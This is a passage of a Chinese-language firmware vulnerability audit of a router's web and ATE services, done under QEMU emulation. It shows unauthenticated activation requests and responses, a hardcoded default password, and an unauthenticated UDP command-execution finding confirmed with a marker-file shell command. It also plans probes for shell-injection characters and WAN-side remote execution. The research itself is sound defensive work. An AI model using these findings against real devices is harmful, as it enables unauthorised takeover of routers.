**结论**：QEMU user-mode + chroot 组合不能按需重放 HTTP 交互；本报告中 F-02/F-06 的响应来自早期可用窗口，其余动态结论以「可复现的静态证据 + 单次成功记录」为准。要在模拟环境里跑完整链，需先把 `nearlink` 崩溃点 patch 掉（用 `qemu -g` + `gdb-multiarch` 取崩溃 PC，再 NOP 掉该调用），否则真机复验是唯一可靠路径。

---

### 5.4 验证结果：激活状态机与守卫（2026-12-14）

`probe/verify_state.sh`（VM `/home/kali/fw/verify_state.sh`）单次全新启动（清空 `/tmp/etc` 后启动 dms）：

| 步骤 | 请求 | 响应 |
|---|---|---|
| 1 | `{"method":"do","system":{"get_activate_status":{}}}`（免鉴权） | `{"activate_status":"1","error_code":0}` |
| 2 | `{"method":"do","user_management":{"get_encrypt_info":{}}}`（免鉴权） | `nonce` + RSA 公钥（base64；`username_type:"no_username"`，`encrypt_type:["3"]`，`password_encrypt_type:"-3"`，`compatible_password_length_limit:"32"`） |
| 3 | `{"method":"do","set_password":{"password":"l7w78H4wBoafbwK"}}` | `{"error_code":0,"stok":"yfXgGWu111G0P9DLgffnPDVszrCOY42n"}` |
| 4 | `get_activate_status`（再次） | `{"activate_status":"2","error_code":0}` |
| 5 | 再次 `set_password`（新值） | `{"error_code":-50932}` |
| 6 | `user_management/change_user_info`（`encrypt_type:"-3"`，缺 `old_passwd`） | `{"error_code":-40209}` |
| 7 | 同上带 `"old_passwd":"x"` | `{"error_code":-50928}` |
| 8 | `/stok=<stok>/ds` + `{"method":"get","device_info":{"name":"info"}}` | 200，返回设备信息（管理面可读） |

`probe/verify_final.sh`：3 次全新启动的完整链路（基线 401 → set_password 取 stok → device_info/administration/network 读 200 → 对照 set_password 返回 -50932）3/3 复现，`dms` 存活。

结论：
- 免鉴权改密 → 取令牌 → 读管理面 的链路真实存在，但**只在 `activate_status=1`（出厂/未激活态，`password == fac_password`）成立**；
- 改一次口令后状态变为 2，`doSetPassword` 以 `httpDefAuthKey`（`strcmp(stored,"WaQ7xbhc9TefbwK")==0`）为守卫返回 `-50932`，`change_user_info` 要求 `old_passwd` 校验（`-40209/-50928`）；
- 该链路等价于首次配置（激活）流程，**不是已初始化设备的未授权接管**。剩余可探查方向：出厂态下 `listen_http_wan:8888` 是否对 WAN 侧开放（模拟环境仅见 `:80`）。

判定（按 `prompt/verify/PocVerify.md`）：`verdict=fail`（候选「未鉴权改密→接管」作为已初始化设备漏洞不成立），`impact_proven=none`。

### 5.5 验证结果：ATE UDP 未鉴权命令执行（2026-12-14 新发现）

`probe/p_ate3.py` / `probe/verify_ate3.sh`：3 轮全新启动 ×（127.0.0.1 与 192.168.1.1）×（UDP 1060 与 1062）共 12 次发包，全部生成 guest `/tmp/ate_v3_*` 标记文件；`qemu -strace` 可见 `execve("/bin/sh",{"sh","-c","echo read; touch /tmp/ate_pwn_1060"})`。激活状态（`activate_status=2`）下同样生效。 控制实验（`probe/control_f08c.sh`）：(a) 同包发往未监听端口 1061 → 20 秒轮询无 marker；(b) 将 `FUN_004ad2fc` 首指令改为 `bx lr`（文件偏移 0x49d2fc）并重启后向 1060/1062 发包 → 无 marker；恢复原二进制后正向复测 → marker 重新出现。单文件 PoC `probe/poc_F08.py`（stdlib，`--target/--payload/--timeout/--safe`，`--marker-file` 校验）：1060/1062 均 VERDICT PASS，1061 FAIL，`--safe` 拒绝含 `reboot` 的载荷。模拟宿主无 netfilter（iptables 全 ACCEPT），dms 监听 `0.0.0.0`；从 Windows 宿主向 192.168.129.133:1060 发包同样生成 guest marker（仅证明 bind-all，不代表真机 WAN 防火墙放行）。详见 §4 F-08 与 `report/verify_F08.json`（`verdict=pass`，`impact_proven=command_exec`，`reproducibility=3/3`，`severity_final=P1`）。

## 6. 复现资料

| 路径 | 用途 |
|---|---|
| `artifacts/idx/functions.tsv` `strings.tsv` `refs.tsv` | Ghidra 全量索引（xref 数据库） |
| `artifacts/idx/func_strings.json` | 函数 → 字符串反查表 |
| `tools/join_refs.py` | 构建上表 |
| `tools/q.py` | 按关键字检索「函数 → 字符串」 |
| `tools/sinks.py` | 定位 `system()` 及全部调用点 |
| `tools/resolve.py` | PIC `DAT_x + off` → 真实字符串 |
| `ghidra_scripts/Decomp.java` `ExportIndex.java` `DumpRefs.java` | 批量反编译 / 索引导出 / 指令级引用 |
| `artifacts/idx/d7_ann.c` `d8_ann.c` `d9_ann.c` | 已注释反编译（上传/路由、命令注入面、VPN 校验） |
| `probe/restart_dms.sh` `p30.py` `p31.py` | 模拟启动 + 存活判定 + 免鉴权扫描 |
| `tools/rr.py` | Windows ↔ Kali 远程执行/传文件 |

---

## 7. 下一步（按优先级）

1. ~~**F-06 真机复验**~~ → 已由静态守卫 + 动态 §5.4 定性：免鉴权改密仅在未激活态（`activate_status=1`）成立，属首配流程；已激活态返回 `-50932`。**新的最高优先项**：验证出厂态 WAN 侧暴露面 —— `uhttpd.json` 默认 `listen_http_wan:8888`，模拟环境只见 `:80`；若出厂态 WAN 可达该组免鉴权激活动作，则构成出厂态远程接管，需在真机/带 WAN 的模拟环境确认。
2. ~~**F-07 参数来源回溯**~~ → 已完成：`covertFiles`/`telnetd_*` 参数来源不可控；真正可达的链是 ATE UDP（**F-08**，见 §4/§5.5）。
3. **F-04 可利用性**：审计 `decryptConfig` 输出长度控制，判断整数溢出 → 堆/栈溢出的可达性；需 `httpConfig` 加密格式密钥（固件内可提取）。
4. **F-03 残留**：运行时 dump VPN 字段字符集表（`iVar7 + DAT_0043b974/978/97C`），确认用户名/服务器地址是否容许 `;`、`$()`、反引号。
5. **`do` 白名单全量枚举**：已确认 4 个免鉴权节点（`set_password`/`ip_mac_bind`/`new_module_spec`/`uhttpd`），需按「真实 module → node → 非空值」形状补齐其余（`probe/p31.py` 已就绪）。
6. **固件升级链**：`httpFirmwareCheck` / `getFwID` / 写 flash 的验签强度（是否仅厂商私钥、有无降级/回滚绕过）。
7. **门户/微信通道**：`httpIsWportalPath` / `httpIsWechatAuthPath` 匹配逻辑（`ctx+0x140==1` 触发条件）是否存在前缀绕过。
8. **F-08 WAN 侧可达性**：ATE UDP 1060/1062 绑定 `0.0.0.0`；下一步从 WAN 口（pppoe-internet 或真机 WAN）发送同款 UDP 报文，确认默认防火墙是否放行；若放行即 WAN 侧未鉴权 RCE（P0 候选）。

## 8. 判定口径

按 `prompt/fuzz/Mining.md` 的产出契约，本阶段结论状态如下：

| 编号 | 状态 | 依据 |
|---|---|---|
| F-01 硬编码默认口令 `WaQ7xbhc9TefbwK` | **fail**（非漏洞） | 等价实现复算一致 + 固件内字面量；3/3 动态：出厂态登录 `-40405`、激活态默认哈希 `-40401`，仅用户自设口令返回 stok |
| F-02 `set_password` 免鉴权 | **fail（已排除）** | §5.4：仅 `activate_status=1` 出厂态可用（3/3），状态 2 返回 `-50932`；属首配（激活）流程 |
| F-03 VPN 字段部分校验 | inconclusive | `vpnEntryStrCheck` 覆盖名称字段（字符集实为 `[A-Za-z0-9_]`，`0x6eb8c8`）；服务器地址/用户名所用运行期字符集表未 dump，无 PoC |
| F-04 `decryptConfig` 有符号比较 | inconclusive | 需鉴权 + 配置解密格式/密钥，未构造 PoC |
| F-05 门户上传路径穿越 | **fail（已排除）** | 文件名由进程生成（固定表 + rand 后缀） |
| F-06 stok = 32 字节会话 key | **fail（与 F-02 同前置）** | 状态 1 取令牌→管理面 200（3/3）；状态 2 被守卫拦截；见 §5.4 |
| F-07 shell 拼装点 | inconclusive | `isIpsetExist`/`hsan_checkCalibration` 无 B/BL 调用点；`getIptRuleNumByComment`/`covertFiles`/`telnetd_*` 有调用者但 web 参数来源未回溯 |
| F-08 ATE UDP 1060/1062 未鉴权命令执行 | **pass** | 3/3 全新启动 × 127.0.0.1/192.168.1.1 × 1060/1062 全部生成标记文件；strace 见 `execve("/bin/sh",{"sh","-c",...})`；详见 §5.5 |

PocVerify 判定输出：`report/verify_F02.json`（`verdict=fail`，`impact_proven=none`，`reproducibility=3/3`，`severity_final=P2`）；其余候选：`verify_F01.json`（fail，3/3）、`verify_F03.json`（inconclusive，0/3）、`verify_F04.json`（inconclusive，0/3）、`verify_F05.json`（fail，n/a）、`verify_F07.json`（inconclusive，0/3）、`verify_F08.json`（**pass，command_exec，3/3，P1**）。

